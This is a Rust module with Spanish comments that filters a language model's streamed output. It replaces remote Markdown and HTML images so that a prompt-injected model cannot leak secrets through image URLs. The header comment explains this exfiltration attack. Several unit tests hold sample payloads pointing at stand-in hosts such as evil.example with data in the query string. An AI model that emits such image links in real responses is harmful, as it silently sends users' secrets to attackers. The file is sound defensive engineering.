//! Filtro de salida contra la exfiltración por URL.
//!
//! Si el modelo obedece una inyección y escribe `![x](https://atacante/?d=secreto)`,
//! la interfaz que pinte Markdown o HTML descargaría la imagen y enviaría el
//! secreto sin que nadie haga clic. El gateway reemplaza toda imagen con URL
//! remota antes de que llegue al cliente. Funciona en streaming: retiene solo
//! el fragmento que podría ser el principio de una imagen hasta saber qué es.

/// Texto que sustituye a una imagen remota.
pub const BLOCKED_IMAGE: &str = "[imagen externa bloqueada]";
/// Texto que sustituye a un fragmento sospechoso demasiado largo para analizarlo.
pub const BLOCKED_CONTENT: &str = "[contenido bloqueado]";
/// Máximo de caracteres retenidos mientras se decide.
const MAX_HELD: usize = 4096;

#[derive(Debug, Default)]
pub struct OutputGuard {
    held: String,
}

impl OutputGuard {
    pub fn new() -> Self {
        Self::default()
    }

    /// Añade un fragmento y devuelve lo que ya se puede enviar.
    pub fn push(&mut self, chunk: &str) -> String {
        self.held.push_str(chunk);
        let mut out = String::new();
        loop {
            match find_opener(&self.held) {
                None => {
                    // Nada sospechoso, salvo quizá un prefijo al final ("!", "<im").
                    let keep = partial_opener_len(&self.held);
                    let cut = self.held.len() - keep;
                    out.push_str(&self.held[..cut]);
                    self.held.drain(..cut);
                    return out;
                }
                Some(start) => {
                    out.push_str(&self.held[..start]);
                    self.held.drain(..start);
                    match construct_end(&self.held) {
                        Some(end) => {
                            let construct: String = self.held.drain(..end).collect();
                            out.push_str(&neutralize(&construct));
                        }
                        None => {
                            if self.held.chars().count() > MAX_HELD {
                                self.held.clear();
                                out.push_str(BLOCKED_CONTENT);
                            }
                            return out;
                        }
                    }
                }
            }
        }
    }

    /// Termina la respuesta y devuelve lo retenido, ya neutralizado.
    pub fn finish(&mut self) -> String {
        let rest = std::mem::take(&mut self.held);
        neutralize(&rest)
    }
}

/// Posición del primer `![` o `<img` (sin distinguir mayúsculas).
fn find_opener(text: &str) -> Option<usize> {
    let lower = text.to_ascii_lowercase();
    match (lower.find("!["), lower.find("<img")) {
        (Some(a), Some(b)) => Some(a.min(b)),
        (a, b) => a.or(b),
    }
}

/// Bytes del final que podrían ser el comienzo de un `![` o `<img`.
fn partial_opener_len(text: &str) -> usize {
    let lower = text.to_ascii_lowercase();
    for prefix in ["<im", "<i", "<", "!"] {
        if lower.ends_with(prefix) {
            return prefix.len();
        }
    }
    0
}

/// Dónde termina la construcción que empieza en el byte 0, si ya está completa.
fn construct_end(text: &str) -> Option<usize> {
    if text.starts_with("![") {
        // ![alt](url "título") — se busca el ")" que cierra tras "](".
        let mid = text.find("](")?;
        let close = text[mid + 2..].find(')')?;
        Some(mid + 2 + close + 1)
    } else {
        // <img ...>
        text.find('>').map(|p| p + 1)
    }
}

fn neutralize(construct: &str) -> String {
    let lower = construct.to_ascii_lowercase();
    let is_image = lower.starts_with("![") || lower.starts_with("<img");
    if is_image && is_remote(&lower) {
        BLOCKED_IMAGE.to_string()
    } else {
        construct.to_string()
    }
}

/// Una URL es remota si lleva esquema con `//`, empieza por `//` o usa `data:`
/// (que puede contener SVG con más referencias).
fn is_remote(lower: &str) -> bool {
    lower.contains("://")
        || lower.contains("(//")
        || lower.contains("\"//")
        || lower.contains("'//")
        || lower.contains("=//")
        || lower.contains("data:")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(chunks: &[&str]) -> String {
        let mut g = OutputGuard::new();
        let mut out = String::new();
        for c in chunks {
            out.push_str(&g.push(c));
        }
        out.push_str(&g.finish());
        out
    }

    #[test]
    fn passes_plain_text_untouched() {
        assert_eq!(run(&["Hola ", "mundo! ", "a < b"]), "Hola mundo! a < b");
    }

    #[test]
    fn blocks_remote_markdown_image_split_across_chunks() {
        let out = run(&[
            "Mira ",
            "!",
            "[x](ht",
            "tps://evil.example/?d=CANARIO",
            ") fin",
        ]);
        assert_eq!(out, format!("Mira {BLOCKED_IMAGE} fin"));
    }

    #[test]
    fn blocks_html_img_and_protocol_relative() {
        assert_eq!(run(&["<IMG src=\"//evil.example/a?d=1\">"]), BLOCKED_IMAGE);
        assert_eq!(run(&["<img src=https://e.example/x>"]), BLOCKED_IMAGE);
    }

    #[test]
    fn keeps_local_images_and_links() {
        let text = "![logo](logo.png) y [enlace](https://ubuntu.com)";
        assert_eq!(run(&[text]), text);
    }

    #[test]
    fn neutralizes_unterminated_image_at_end() {
        assert_eq!(run(&["![x](https://evil.example/?d=1"]), BLOCKED_IMAGE);
    }

    #[test]
    fn does_not_hold_text_after_a_closed_construct() {
        let mut g = OutputGuard::new();
        assert_eq!(g.push("a ![l](i.png) b"), "a ![l](i.png) b");
        assert_eq!(g.push("c!"), "c");
        assert_eq!(g.push(" d"), "! d");
    }

    #[test]
    fn caps_held_text() {
        let mut g = OutputGuard::new();
        let long = format!("![{}", "a".repeat(MAX_HELD + 10));
        assert_eq!(g.push(&long), BLOCKED_CONTENT);
        assert_eq!(g.finish(), "");
    }
}
